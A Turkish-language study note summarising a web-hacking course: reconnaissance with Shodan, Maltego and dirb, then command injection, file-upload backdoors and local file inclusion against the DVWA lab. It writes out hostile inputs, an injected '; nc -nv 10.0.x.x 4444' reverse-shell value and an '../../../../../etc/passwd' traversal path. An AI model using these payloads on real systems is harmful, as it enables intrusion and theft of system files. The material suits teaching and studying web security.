---
baslik: "Eğitim: Web Hacking, Bilgi Toplama & Shodan (Kaynak Özeti)"
etiketler: [kaynak, web-hacking, bilgi-toplama, shodan, maltego, lfi, rce]
kategori: kaynak
olusturulma: 2026-04-08
guncelleme: 2026-04-08
kaynak_sayisi: 0
ilgili_kaynaklar: [153 Shodan Giriş.txt, 154 Shodan Nedir.txt, 156 Filtreleme.txt, 157 Zafiyet Olan Servisleri Bulmak.txt, 161 Yeniden Maltego.txt, 162 Netcraft.txt, 165 Robots.txt, 166 Alt Adresler.txt, 168 Kod Uygulama Açığı.txt, 169 Ters TCP Komutları.txt, 170 Dosya Yükleme Açıkları.txt, 171 Dosya Barındırma Açıkları.txt]
---

# Eğitim: Web Hacking, Bilgi Toplama & Shodan

> **Kaynak dosyalar:** Ders 153–171 (19 dosya)
> **İşlenme tarihi:** 2026-04-08

## Özet

Bu eğitim bloğunda, bir web uygulamasına (veya sunucusuna) sızma testleri gerçekleştirirken uyulması gereken **Bilgi Toplama (Reconnaissance)** metodolojisi adım adım işlenmiştir. İnternete açık sistemleri haritalandıran [[shodan]], ilişkisel ağları çıkaran [[maltego]] kullanılmış, ardından DVWA üzerinde Command Execution, File Upload ve File Inclusion açıkları sömürülerek **Ters Bağlantı (Reverse Shell)** elde etme pratikleri gerçekleştirilmiştir.

## Temel Çıkarımlar

1. **İnternetin Karanlık Arama Motoru ([[shodan]]):** Web kamerası (Webcam), buzdolabı, rüzgar tribünü veya uydu gibi ağa bağlı her türlü IoT cihazın güvenlik açıklarını doğrudan endeksler. Filtreler `os:"Windows XP" port:22` şeklinde kullanılabilir.
2. **Pasif Keşif (Passive Reconnaissance):** Hedef sisteme hiç dokunmadan `Netcraft`, `Whois`, Reverse-IP gibi internet sitelerinden sitenin kodlandığı diller, e-posta sunucuları, e-ticaret plugin verilerini çekme olayıdır (Bkz: [[bilgi-toplama]]).
3. **Gizli Uç Noktaların Tespiti:** Bir web sitesinde düğmesi bulunmasa da arka planda var olan `/admin` gibi klasörler [[dirb]] ile (Wordlist dayatarak), alt domainler (Örn: `test.facebook.com`) ise Subbrute.py aracıyla brute-force zorlamasıyla çıkartılır.
4. **[[komut-enjeksiyonu]] (Command Execution):** Zafiyetli bir Ping formuna girilen değere `; ls` ya da `; nc -nv 10.0.x.x 4444` ekleyerek Linux/Windows kabuğuna komut sızdırma sanatıdır. 
5. **[[dosya-yukleme-acigi]] (File Upload) & Backdoor İşlemi:** Sunucu, masum bir `resim.jpg` dosyası beklerken, içine bir PHP çalıştırıcısı saklanarak yüklenen sömürülerdir. Genelde [[weevely]] aracı ile otomatik PHP zararlıları üretilerek yüklenir.
6. **[[dosya-barindirma-acigi]] (LFI - Local File Inclusion):** `?page=include.php` şeklindeki URL parametrelerinin değiştirilip yerine `../../../../../etc/passwd` yazılarak sunucu içindeki kritik sistem dosyalarının browser üzerinden çalınmasıdır.

## Kaynaktan Oluşturulan/Güncellenen Sayfalar

- **Kavramlar:** [[bilgi-toplama]], [[reverse-shell]], [[komut-enjeksiyonu]], [[dosya-yukleme-acigi]], [[dosya-barindirma-acigi]]
- **Varlıklar:** [[shodan]], [[maltego]], [[dirb]], [[weevely]]
